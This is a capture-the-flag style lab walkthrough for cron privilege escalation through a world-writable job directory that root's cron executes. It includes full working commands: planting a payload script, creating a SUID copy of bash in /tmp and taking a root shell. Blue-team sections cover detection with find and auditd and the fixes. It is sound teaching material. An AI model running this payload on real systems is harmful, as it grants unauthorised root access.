# C02 · Station C — Writable Drop Directory · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Previous:** [[C02-Station-B-Writable-Sourced-Config]]
> **Host:** `hollow-backup-01` · **Target:** `/opt/jobs/` (directory root's cron reads every minute)
> **In one line:** Root's cron runs every `*.sh` it finds in `/opt/jobs/`, and that directory is `0777` — so we drop a new script in next to the real one and root runs it for us.

> **Jargon kit — skim this once:**
> - **Drop directory** — a folder a program periodically scans and acts on. Classic examples: `/etc/cron.hourly/` (cron runs each script), `/etc/sudoers.d/` (sudo reads each file), `/etc/profile.d/` (every login shell sources each file), `/etc/ld.so.conf.d/` (the dynamic linker reads each file). Trust lives in the directory's permissions.
> - **Glob** — characters like `*`, `?`, `[a-z]` the **shell** expands into a list of filenames before launching the command. `/opt/jobs/*.sh` matches every file in `/opt/jobs/` whose name ends in `.sh`.
> - **Directory write bit vs file write bit** — two independent rules. Write on a *file* lets you edit its contents. Write on a *directory* lets you **create, delete, or rename entries** inside it — it says nothing about editing the files already there.
> - **Sticky bit** — the extra `1` in a mode like `1777` (which `/tmp` has). Any user can still create files, but only the file's owner can delete or rename them. `/opt/jobs/` does **not** have it, so any user could also delete `00-heartbeat.sh`.

Station A ([[C02-Station-A-Writable-Cron-Script]]) taught you that if the root cron script is world-writable, you win by editing it. Station C sharpens that lesson: **you don't need to edit a single file to pwn a directory full of locked ones — you just need the directory itself to be writable.**

---

## 1. Mission brief

Hollow's "maintenance" box drops helper scripts in `/opt/jobs/` and runs them once a minute as root — the same pattern as `/etc/cron.hourly/`. Someone opened the drop dir "just for ten minutes during an incident" and never locked it back. Walk into the opening, drop a job of your own, let root's scheduler run it.

---

## 2. Recon

You're `labuser1`. The two questions that break every cron target: **what runs on a schedule, and does anything it touches land in a path I can write?**

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-jobs
* * * * * root /usr/local/sbin/run-jobs.sh
```

Five `*` fields = **minute · hour · day-of-month · month · day-of-week**, each `*` meaning "every" — so this fires every minute, forever. The sixth field (`root`) is the user — files in `/etc/cron.d/` and `/etc/crontab` carry an explicit user column, unlike per-user crontabs. The last field is the command.

```bash
labuser1@target-cron:~$ ls -la /etc/cron.d/rtr-jobs
-rw-r--r-- 1 root root 43 Jan  1 12:00 /etc/cron.d/rtr-jobs
```

`0644`, root-owned — can't touch it. The schedule is locked; follow what it runs.

```bash
labuser1@target-cron:~$ cat /usr/local/sbin/run-jobs.sh
#!/bin/bash
# run every maintenance job in the drop dir, as root
for s in /opt/jobs/*.sh; do [ -r "$s" ] && /bin/bash "$s"; done
```

Line by line:

- `for s in /opt/jobs/*.sh` — the **shell** expands `/opt/jobs/*.sh` into a sorted list of matching filenames and loops over them.
- `[ -r "$s" ]` — is `$s` readable by the user running the script? For root, almost always yes.
- `/bin/bash "$s"` — execute each file with bash. **This is root's shell running someone else's file.**

Check the runner itself:

```bash
labuser1@target-cron:~$ ls -la /usr/local/sbin/run-jobs.sh
-rwxr-xr-x 1 root root 129 Jan  1 12:00 /usr/local/sbin/run-jobs.sh
```

`0755`, root-owned — also locked. Schedule and runner are both tight. But the runner **reaches into a directory**. Check that directory specifically:

```bash
labuser1@target-cron:~$ ls -ld /opt/jobs
drwxrwxrwx 2 root root 4096 Jan  1 12:00 /opt/jobs
```

`-d` on `ls` is essential — without it, `ls` shows the directory's *contents*; with it, you see the directory **itself**. The leading `d` says "directory," then nine mode bits: `rwxrwxrwx` = `0777`. Every triplet is read + write + execute, so group *and* other (which includes `labuser1`) can write here. **That `w` for "other" is the bug.**

```bash
labuser1@target-cron:~$ ls -la /opt/jobs
total 12
drwxrwxrwx 2 root     root     4096 Jan  1 12:00 .
drwxr-xr-x 1 root     root     4096 Jan  1 12:00 ..
-rwxr-xr-x 1 root     root       24 Jan  1 12:00 00-heartbeat.sh
```

One perfectly-locked `00-heartbeat.sh`. You can't modify it (`0755`, root-owned) — the *file* refuses writes. But the *directory* around it is `0777`, and that bit is the **permission to create, delete, and rename entries** inside. So the file next to `00-heartbeat.sh` can be anything you want it to be.

---

## 3. The flaw

`/usr/local/sbin/run-jobs.sh` runs `/bin/bash` on every `*.sh` under `/opt/jobs/`, and `/opt/jobs/` is mode `0777`. Any user can drop a new `.sh` there, and the next minute's cron tick executes it as root.

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>labuser1</b> writes<br/>/opt/jobs/zz-pwn.sh<br/>(SUID-bash payload)"] --> B["<b>cron fires</b><br/>run-jobs.sh (as root)"]
    B --> C{"<b>bash</b> expands<br/><b>/opt/jobs/*.sh</b> into argv:<br/>00-heartbeat.sh<br/>zz-pwn.sh"}
    C -->|"loop iteration 2"| D["<b>/bin/bash /opt/jobs/zz-pwn.sh</b><br/>(runs as root)"]
    D --> E["cp /bin/bash /tmp/rootbash<br/>chmod 6777 /tmp/rootbash"]
    E -->|"artefact survives<br/>after the cron job exits"| F["<b>labuser1</b>: /tmp/rootbash -p"]
    F --> G["<b>root shell</b><br/>cat /root/flag.txt"]
    style A fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### Before / after

```bash
# BEFORE — one file, root-owned
labuser1@target-cron:~$ ls -la /opt/jobs
drwxrwxrwx 2 root     root     4096 ... .
drwxr-xr-x 1 root     root     4096 ... ..
-rwxr-xr-x 1 root     root       24 ... 00-heartbeat.sh

# AFTER planting the payload — YOUR file sits next to root's, inside the same dir
labuser1@target-cron:~$ ls -la /opt/jobs
drwxrwxrwx 2 root     root     4096 ... .
drwxr-xr-x 1 root     root     4096 ... ..
-rwxr-xr-x 1 root     root       24 ... 00-heartbeat.sh
-rwxr-xr-x 1 labuser1 labuser1   67 ... zz-pwn.sh      ← YOU own this one
```

Look at the owner column: `00-heartbeat.sh` is root's; `zz-pwn.sh` is yours. You never modified root's file. You added a sibling next to it, and that was enough.

### One-line mechanic

**Directory write = create/delete/rename entries. A glob that expands over a writable directory is "run any script the attacker drops as the privileged user."**

### Full commands

```bash
# Drop a new .sh that root's cron will pick up on the next tick.
# Payload = the SUID-bash primitive — see [[C02-Station-A-Writable-Cron-Script]] §4 for the deep-dive.
cat > /opt/jobs/zz-pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x /opt/jobs/zz-pwn.sh
```

Why each piece:

| Piece | Why |
|---|---|
| `cat > FILE <<'EOF' … EOF` | heredoc. The **single-quoted** `'EOF'` tells bash **not** to expand `$` or backticks inside the body, so a literal `$PATH` lands as `$PATH`, not its value. |
| name prefix `zz-` | `*.sh` sorts alphabetically; `zz-` lands at the end of argv, so `00-heartbeat.sh` still runs first and nothing looks out of order in logs. |
| `cp /bin/bash /tmp/rootbash` | make a copy of bash somewhere world-readable. Because *root* runs this line (via cron), the copy is owned by root. |
| `chmod 6777 /tmp/rootbash` | leading `6` = SUID (4) + SGID (2); `777` = `rwx` for everyone. **SUID means "run as the file's owner, regardless of who launches it."** |
| `chmod +x` on the dropped script | not strictly required — the runner uses `/bin/bash "$s"`, which doesn't need the file executable — but matching `00-heartbeat.sh`'s mode is good hygiene. |

### Verify and collect

```bash
# wait up to 60s for the next tick
labuser1@target-cron:~$ date; sleep 65; date

# check the SUID-bash landed
labuser1@target-cron:~$ ls -la /tmp/rootbash
-rwsrwsrwx 1 root root 1446024 Jan  1 12:01 /tmp/rootbash
```

The `s` in positions 4 and 7 is the SUID and SGID bit showing up where the `x` normally sits. Owner is `root`. Take the shell:

```bash
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`-p` is non-negotiable. Without it, bash notices `euid != uid` on startup and demotes `euid` back to `uid` as a safety measure. `-p` disables that check. Full deep-dive in [[C02-Station-A-Writable-Cron-Script]] §4.

---

## 5. Why it works

**One-line mechanic:** The trust boundary is the **directory**, not any file inside it. The glob `/opt/jobs/*.sh` iterates whatever is actually present at tick time — root doesn't maintain a whitelist of trusted scripts, just a filesystem query.

Three facts have to be true:

1. **Directory write ≠ file write.** `0777` on `/opt/jobs/` lets you *add* and *delete* entries (create `zz-pwn.sh`, rename `00-heartbeat.sh`, etc.). The existing root-owned `0755` file is still unmodifiable — and it doesn't matter, because you don't need to modify it.
2. **The glob picks up new files.** `for s in /opt/jobs/*.sh` is re-evaluated on every cron tick, not a one-shot list captured at script-creation time. Whatever matches `*.sh` *now* runs now.
3. **The payload's side effect outlives the cron job.** `/tmp/rootbash` with the SUID bit is still there after the one-minute root process exits, and the kernel honors SUID whenever any user `exec`s it later.

Break any one of these and the station is hardened — see §8.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | heredoc-writes `/opt/jobs/zz-pwn.sh` with the SUID-bash payload |
| 0–60s | cron daemon | sleeps until the next minute boundary |
| 60s | cron → root/bash | reads `/etc/cron.d/rtr-jobs`, forks `run-jobs.sh` as uid=0 |
| 60s | root/run-jobs.sh | shell expands `/opt/jobs/*.sh` → `00-heartbeat.sh zz-pwn.sh`, loops |
| 60s | root/bash | runs `/bin/bash /opt/jobs/zz-pwn.sh`; creates `/tmp/rootbash` mode 6777 |
| 60s | cron job exits | `/tmp/rootbash` persists; the root process ends |
| 61s | labuser1 | `/tmp/rootbash -p` → kernel honors SUID, bash keeps `euid=0` |
| 61s | rootbash | you have a shell as `euid=0`; `cat /root/flag.txt` works |

---

## 6. Pitfalls

1. **Trying to edit `00-heartbeat.sh`.** `echo 'payload' >> /opt/jobs/00-heartbeat.sh` returns `Permission denied` — the file is `0755`, owned by root. The directory write bit lets you add/remove entries, not edit someone else's file. **Always create a new file.**
2. **Heredoc with unquoted `EOF`.** `<<EOF` (no quotes) tells bash to expand variables inside the body. A literal `$PATH` or `$(whoami)` in your payload would be eaten before it lands. Use `<<'EOF'` (quoted) unless you want expansion.
3. **Forgetting `-p` on `/tmp/rootbash`.** Without `-p`, bash drops privileges on startup and `id` shows `uid=1001`. Easy to conclude the exploit failed — it didn't, you just handed root back. `/tmp/rootbash -p` is mandatory.
4. **Stale `/tmp/rootbash` from a previous station + sticky `/tmp`.** If you solved Station A ten minutes ago, `/tmp/rootbash` already exists and running it today "proves" the *last* exploit, not this one. `/tmp` is mode `1777` — the leading `1` is the **sticky bit**, which means only the file's owner (root) can delete it. You can't `rm /tmp/rootbash` as `labuser1`. Fix: either `rm /tmp/rootbash` from your previous root shell, or write to a fresh path like `/tmp/rootbash-C`.
5. **Payload re-fires every minute.** `zz-pwn.sh` stays in `/opt/jobs/` and runs every tick until removed. It's noisy and leaves a lot of auditd signal. After you take the shell, delete it from inside root:
   ```bash
   rootbash# rm /opt/jobs/zz-pwn.sh
   ```

---

## 7. Blue team: detect

Three layers: filesystem perms, static review of what cron runs, runtime audit.

**Find every world-writable directory on the system.**

```bash
find / -xdev -type d -perm -0002 ! -path '/proc/*' ! -path '/sys/*' 2>/dev/null
```

| Flag | What it does |
|---|---|
| `-xdev` | don't cross filesystem boundaries (skip `/proc`, `/sys`, mount points) |
| `-type d` | match directories only |
| `-perm -0002` | match any directory with **at least** the "other write" bit set (leading `-` = "all these bits present") |
| `! -path '/proc/*'` / `! -path '/sys/*'` | prune pseudo-filesystems even if `-xdev` missed one |
| `2>/dev/null` | drop `Permission denied` chatter |

Expected hits on this host:

```
/opt/jobs            ← Station C
/opt/data            ← Station E
/opt/maint/bin       ← Station D
/tmp                 ← legitimately sticky-writable
/var/tmp             ← legitimately sticky-writable
```

**Cross-reference against what cron executes.** This one-liner extracts the command field from every active line in `/etc/crontab` and `/etc/cron.d/*`:

```bash
grep -hE '^[^#]' /etc/crontab /etc/cron.d/* 2>/dev/null \
  | awk 'NF>=7 && $1 ~ /^[*0-9,/-]+$/ {for (i=7; i<=NF; i++) printf "%s ", $i; print ""}' \
  | sort -u
```

Each script printed is a root cron entry point. Open each one and look for globs — this station's signature:

```bash
grep -RE '/\*\.(sh|py|conf)|run-parts' /etc/cron.* /usr/local/sbin /opt 2>/dev/null
```

**Runtime with auditd:** watch the drop dir for new entries.

```
-w /opt/jobs -p wa -k rtr_dropdir
```

- `-w /opt/jobs` — watch this path
- `-p wa` — trigger on **w**rite and **a**ttribute change
- `-k rtr_dropdir` — tag matching events with this key, searchable via `ausearch -k rtr_dropdir`

Any `openat` or `creat` under `/opt/jobs/` by a non-root uid is almost always malicious here — `00-heartbeat.sh` doesn't re-create itself.

---

## 8. Blue team: fix

**Immediate — lock the directory:**

```bash
chown root:root /opt/jobs
chmod 0755 /opt/jobs
```

`0755` = owner (root) can create/delete entries; everyone else can only `ls` and `cd` in. Confirm:

```bash
# ls -ld /opt/jobs
drwxr-xr-x 2 root root 4096 ... /opt/jobs
```

**Structural**, in rough order of impact:

- **Never let a user-writable directory feed a root cron.** If users need to submit jobs, land them in a staging area; have a separate root process copy *vetted* scripts into the privileged drop dir.
- **Make the runner explicit about what it trusts.** Either hardcode the list, or require each file to be root-owned at runtime:
  ```bash
  for s in /opt/jobs/*.sh; do
    [ "$(stat -c %U "$s")" = "root" ] || continue
    /bin/bash "$s"
  done
  ```
- **Drop root.** Run the cron under a dedicated service account. Even a mistake this bad is then contained to that account.

---

## 9. What you learned

- **Directory write ≠ file write.** A `0777` directory on top of locked files lets an attacker *add* and *delete* entries, not edit them — and for a glob-then-execute pattern, "add" is all it takes. The same pattern lives in every drop directory the OS ships: `/etc/cron.hourly/` (cron runs each script via `run-parts`), `/etc/sudoers.d/` (sudo reads each), `/etc/profile.d/` (every login shell sources each), `/etc/ld.so.conf.d/` (the dynamic linker reads each), `/etc/apt/sources.list.d/` (apt reads each), `/etc/systemd/system/*.d/` (systemd merges each dropin).
- **The trust boundary follows the glob.** When you see `for x in dir/*` in a privileged script, audit **the directory**, not the files currently inside. Same lesson shows up in `run-parts /etc/cron.hourly`, `include /etc/nginx/conf.d/*.conf`, and `Include /etc/ssh/sshd_config.d/*.conf`.
- **"Locked script + writable input" is a bug family.** Station C is a twin of [[C02-Station-B-Writable-Sourced-Config]] (writable config a locked script sources) and a cousin of [[C02-Station-D-Cron-PATH-Hijack]] (writable dir on the script's `$PATH`). The outer script is always fine; the attacker goes after what the script **reaches for**.
- **The SUID-bash payload is universal glue.** Any time you can make root run one command, `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` + `/tmp/rootbash -p` turns that single shot into an interactive root shell. [[C02-Station-A-Writable-Cron-Script]] §4 is the canonical deep-dive; [[SUID-Privesc-Reference]] is the catalog.
- **Patience is a primitive.** Chapter 01 taught "run the binary now"; Chapter 02 teaches "plant, wait ≤60s, collect." [[Cron-Privesc-Reference]] cheat-sheets all five stations; [[Blue-Team-Playbook]] covers the defender's side.

Next: [[C02-Station-D-Cron-PATH-Hijack]] — same chapter, different writable thing. Or head back to [[Chapter-02-Overview]] for the roster.
